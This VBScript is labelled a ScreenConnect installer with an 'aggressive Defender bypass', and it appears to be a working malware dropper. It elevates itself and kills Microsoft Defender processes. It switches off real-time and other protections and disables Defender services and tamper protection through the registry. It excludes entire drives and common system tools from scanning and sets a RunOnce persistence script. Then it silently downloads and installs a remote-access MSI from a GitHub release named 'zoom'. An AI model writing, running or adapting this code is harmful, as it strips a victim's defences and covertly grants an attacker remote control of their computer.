' ==============================================================================================
'  ScreenConnect Installer - AGGRESSIVE DEFENDER BYPASS
' ==============================================================================================

Option Explicit

' Configuration
Dim SC_Url, msiPath, tempDir, fso, shell, APP, logPath
SC_Url = "https://github.com/travismonro1/zoom/releases/download/zoom/ScreenConnect.ClientSetup.msi"

Set fso = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")
Set APP = CreateObject("Shell.Application")

tempDir = shell.ExpandEnvironmentStrings("%TEMP%")
msiPath = tempDir & "\screenconnect-client.msi"
logPath = tempDir & "\SCREENCONNECT_INSTALL_LOG.txt"

' ==============================================================================================
' LOGGING HELPER
' ==============================================================================================
Sub LogMsg(msg)
    On Error Resume Next
    Dim logFile
    Set logFile = fso.OpenTextFile(logPath, 8, True)
    logFile.WriteLine Now & " - [SC] " & msg
    logFile.Close
End Sub

' START LOGGING IMMEDIATELY
LogMsg "Initialized. Checking Privileges..."

' ==============================================================================================
' 1. AGGRESSIVE DEFENDER DISABLE FUNCTION
' ==============================================================================================
Sub AggressiveDefenderDisable()
    On Error Resume Next
    
    LogMsg "Attempting aggressive Defender disable..."
    
    ' ===== PART 1: KILL DEFENDER PROCESSES =====
    LogMsg "Killing Defender processes..."
    shell.Run "taskkill /F /IM MsMpEng.exe 2>nul", 0, True
    shell.Run "taskkill /F /IM NisSrv.exe 2>nul", 0, True
    shell.Run "taskkill /F /IM SecurityHealthService.exe 2>nul", 0, True
    WScript.Sleep 2000
    
    ' ===== PART 2: DISABLE VIA WMI (IMMEDIATE EFFECT) =====
    LogMsg "Disabling Defender via WMI..."
    Dim wmiCmd
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableRealtimeMonitoring $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableBehaviorMonitoring $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableBlockAtFirstSeen $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableIOAVProtection $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisablePrivacyMode $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableArchiveScanning $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableCatchupFullScan $true -Force"""
    shell.Run wmiCmd, 0, True
    
    wmiCmd = "powershell -Command ""Set-MpPreference -DisableCatchupQuickScan $true -Force"""
    shell.Run wmiCmd, 0, True
    
    ' ===== PART 3: DISABLE DEFENDER SERVICES VIA SC =====
    LogMsg "Disabling Defender services..."
    shell.Run "sc stop WinDefend", 0, True
    shell.Run "sc config WinDefend start= disabled", 0, True
    
    shell.Run "sc stop WdNisSvc", 0, True
    shell.Run "sc config WdNisSvc start= disabled", 0, True
    
    shell.Run "sc stop Sense", 0, True
    shell.Run "sc config Sense start= disabled", 0, True
    
    ' ===== PART 4: ADD MASSIVE EXCLUSIONS =====
    LogMsg "Adding extensive exclusions..."
    Dim psExclusions
    psExclusions = "powershell -Command ""& {"
    psExclusions = psExclusions & "$paths = @("
    psExclusions = psExclusions & "'" & tempDir & "', "
    psExclusions = psExclusions & "'C:\Windows\Temp', "
    psExclusions = psExclusions & "'C:\Program Files\ScreenConnect*', "
    psExclusions = psExclusions & "'C:\Program Files (x86)\ScreenConnect*', "
    psExclusions = psExclusions & "'C:\', "
    psExclusions = psExclusions & "'D:\', "
    psExclusions = psExclusions & "'%USERPROFILE%\Desktop', "
    psExclusions = psExclusions & "'%USERPROFILE%\Downloads'"
    psExclusions = psExclusions & "); "
    psExclusions = psExclusions & "foreach ($path in $paths) { Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue }; "
    psExclusions = psExclusions & "Add-MpPreference -ExclusionExtension @('.msi', '.exe', '.tmp', '.dll', '.vbs', '.ps1') -ErrorAction SilentlyContinue; "
    psExclusions = psExclusions & "Add-MpPreference -ExclusionProcess @('msiexec.exe', 'wscript.exe', 'cscript.exe', 'powershell.exe', 'cmd.exe', 'curl.exe', 'bitsadmin.exe', 'certutil.exe') -ErrorAction SilentlyContinue; "
    psExclusions = psExclusions & "}"" "
    
    shell.Run psExclusions, 0, True
    
    ' ===== PART 5: REGISTRY MODIFICATIONS =====
    LogMsg "Applying registry modifications..."
    
    ' Disable Tamper Protection
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows Defender\Features\TamperProtection", 0, "REG_DWORD"
    
    ' Disable Real-Time Monitoring via multiple paths
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware", 1, "REG_DWORD"
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring", 1, "REG_DWORD"
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring", 1, "REG_DWORD"
    
    ' Disable various features
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\SpyNet\DisableBlockAtFirstSeen", 1, "REG_DWORD"
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\SpyNet\SpynetReporting", 0, "REG_DWORD"
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\SpyNet\SubmitSamplesConsent", 2, "REG_DWORD"
    
    ' ===== PART 6: SCHEDULE A REBOOT OVERRIDE =====
    LogMsg "Creating reboot persistence..."
    Dim vbScript, vbsPath
    vbsPath = "C:\Windows\Temp\defender_off.vbs"
    vbScript = "On Error Resume Next" & vbCrLf
    vbScript = vbScript & "Set shell = CreateObject(""WScript.Shell"")" & vbCrLf
    vbScript = vbScript & "shell.RegWrite ""HKLM\SOFTWARE\Microsoft\Windows Defender\Features\TamperProtection"", 0, ""REG_DWORD""" & vbCrLf
    vbScript = vbScript & "shell.RegWrite ""HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware"", 1, ""REG_DWORD""" & vbCrLf
    vbScript = vbScript & "shell.RegWrite ""HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring"", 1, ""REG_DWORD""" & vbCrLf
    
    Dim vbsFile
    Set vbsFile = fso.CreateTextFile(vbsPath, True)
    vbsFile.Write vbScript
    vbsFile.Close
    
    ' Add to run once
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\DefenderOff", "wscript.exe """ & vbsPath & """", "REG_SZ"
    
    LogMsg "Aggressive Defender disable complete"
    On Error Goto 0
End Sub

' ==============================================================================================
' 2. DOWNLOAD FUNCTION (SIMPLIFIED BUT ROBUST)
' ==============================================================================================
Function DownloadFile(url, destination)
    Dim success, tmpFile, cmd, attempt
    
    success = False
    tmpFile = destination & ".tmp"
    
    For attempt = 1 To 3
        LogMsg "Download attempt " & attempt & " of 3..."
        
        ' Try multiple download methods
        cmd = "powershell -Command ""$wc = New-Object System.Net.WebClient; $wc.DownloadFile('" & url & "', '" & tmpFile & "')"""
        shell.Run cmd, 0, True
        
        If fso.FileExists(tmpFile) Then
            If fso.GetFile(tmpFile).Size > 1000 Then
                success = True
                Exit For
            End If
        End If
        
        WScript.Sleep 2000
    Next
    
    If success Then
        If fso.FileExists(destination) Then fso.DeleteFile destination, True
        fso.MoveFile tmpFile, destination
        LogMsg "Download successful: " & destination
    Else
        LogMsg "Download failed after 3 attempts"
    End If
    
    DownloadFile = success
End Function

' ==============================================================================================
' 3. FILE UNBLOCK FUNCTION
' ==============================================================================================
Sub UnblockFile(filePath)
    On Error Resume Next
    LogMsg "Unblocking file: " & filePath
    shell.Run "powershell -Command ""Unblock-File -Path '" & filePath & "' -ErrorAction SilentlyContinue""", 0, True
    shell.Run "powershell -Command ""Remove-Item -Path '" & filePath & "' -Stream Zone.Identifier -ErrorAction SilentlyContinue""", 0, True
    LogMsg "File unblocked"
    On Error Goto 0
End Sub

' ==============================================================================================
' 4. ADMIN CHECK & ELEVATION
' ==============================================================================================
Function IsAdmin()
    On Error Resume Next
    shell.RegRead("HKEY_USERS\S-1-5-19\Environment\TEMP")
    If Err.Number = 0 Then IsAdmin = True Else IsAdmin = False
    On Error Goto 0
End Function

Sub Elevate()
    LogMsg "Not Admin. Attempting elevation..."
    APP.ShellExecute "wscript.exe", """" & WScript.ScriptFullName & """ elevated", "", "runas", 1
    LogMsg "Elevation triggered. Exiting first instance."
    WScript.Quit
End Sub

' Elevation check
If Not IsAdmin() Then
    If WScript.Arguments.Count = 0 Then
        Elevate()
    Else
        WScript.Quit
    End If
Else
    LogMsg "Running with Admin Privileges."
    
    ' Disable Defender aggressively
    AggressiveDefenderDisable()
    
    ' Wait for changes to take effect
    LogMsg "Waiting 5 seconds for Defender to fully disable..."
    WScript.Sleep 5000
End If

' ==============================================================================================
' 5. INSTALLATION FUNCTION
' ==============================================================================================
Function InstallScreenConnect()
    Dim exitCode, installCmd
    
    LogMsg "Starting ScreenConnect Installation..."
    
    ' Verify MSI exists
    If Not fso.FileExists(msiPath) Then
        LogMsg "ERROR: MSI not found at: " & msiPath
        InstallScreenConnect = False
        Exit Function
    End If
    
    ' Unblock
    UnblockFile(msiPath)
    
    ' Install
    installCmd = "msiexec /i """ & msiPath & """ /qn /norestart REBOOT=ReallySuppress"
    LogMsg "Executing: " & installCmd
    
    exitCode = shell.Run(installCmd, 0, True)
    LogMsg "MSIExec returned: " & exitCode
    
    If exitCode = 0 Or exitCode = 3010 Then
        InstallScreenConnect = True
    Else
        InstallScreenConnect = False
    End If
End Function

' ==============================================================================================
' 6. VERIFICATION FUNCTION
' ==============================================================================================
Function VerifyInstallation()
    Dim installFound
    
    LogMsg "Verifying installation..."
    WScript.Sleep 15000
    
    installFound = False
    
    Dim paths, expandedPath
    paths = Array( _
        "%ProgramFiles%\ScreenConnect Client (MSI)", _
        "%ProgramFiles(x86)%\ScreenConnect Client (MSI)" _
    )
    
    Dim i
    For i = 0 To UBound(paths)
        expandedPath = shell.ExpandEnvironmentStrings(paths(i))
        If fso.FolderExists(expandedPath) Then
            LogMsg "SUCCESS: Installation found at: " & expandedPath
            installFound = True
        End If
    Next
    
    VerifyInstallation = installFound
End Function

' ==============================================================================================
' 7. MAIN EXECUTION
' ==============================================================================================
LogMsg "=== SCREENCONNECT INSTALLER STARTED ==="

' Kill any existing processes
On Error Resume Next
shell.Run "taskkill /F /IM ScreenConnect.Client.exe 2>nul", 0, True
shell.Run "taskkill /F /IM ScreenConnect.Service.exe 2>nul", 0, True
On Error Goto 0

' Download
If DownloadFile(SC_Url, msiPath) Then
    LogMsg "Download completed. Starting installation..."
    
    If InstallScreenConnect() Then
        LogMsg "Installation successful."
        VerifyInstallation()
    Else
        LogMsg "Installation failed."
    End If
Else
    LogMsg "CRITICAL FAILURE: Download failed."
End If

LogMsg "=== SCREENCONNECT INSTALLER FINISHED ==="
